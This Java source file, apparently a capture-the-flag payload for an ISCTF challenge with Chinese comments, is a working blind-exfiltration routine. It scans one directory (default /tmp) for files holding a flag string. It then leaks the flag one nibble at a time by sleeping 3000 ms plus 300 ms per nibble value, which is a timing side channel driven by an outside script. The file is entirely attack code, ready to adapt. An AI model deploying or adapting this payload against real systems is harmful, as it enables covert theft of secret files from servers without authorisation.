import java.nio.file.*;
import java.nio.charset.StandardCharsets;

// 扫【给定目录】下的一层文件，找含 flag 的文件，按 ASCII 半字节编码回传（偶低奇高，两发一字符）
// 只写目录路径，不用写文件名——适合文件名很长、不想盲读长路径的场景
public class ScanDir {
    static final int IDX = 0;                    // 半字节序号，脚本每轮自动改
    static final String DIR = "/tmp";            // ← 换成 flag 所在【目录】的路径（不是文件）

    public static void open() {
        String val = null;
        // newDirectoryStream 只列这一层，不递归；try-with-resources 保证关流
        try (DirectoryStream<Path> ds = Files.newDirectoryStream(Paths.get(DIR))) {
            for (Path p : ds) {
                if (!Files.isRegularFile(p)) continue;      // 跳过子目录
                if (Files.size(p) > 500000) continue;       // 跳过超大文件，避免慢读/OOM
                String c = new String(Files.readAllBytes(p), StandardCharsets.UTF_8);
                int i = c.indexOf("ISCTF{");
                if (i < 0) i = c.toLowerCase().indexOf("flag{");
                if (i < 0) continue;
                int e = c.indexOf('}', i);
                if (e >= 0) { val = c.substring(i, e + 1); break; }   // 命中即停
            }
        } catch (Throwable t) {}

        // 编码段与 ScanEnv / ScanFile 完全一致，不用改
        try {
            if (val == null || IDX / 2 >= val.length()) {
                Thread.sleep(9000L); return;   // 读完 / 没找到 哨兵
            }
            int ch = val.charAt(IDX / 2);
            int nib = (IDX % 2 == 0) ? (ch & 15) : ((ch >> 4) & 15);
            Thread.sleep(3000L + 300L * nib);
        } catch (Throwable t) {}
    }
}
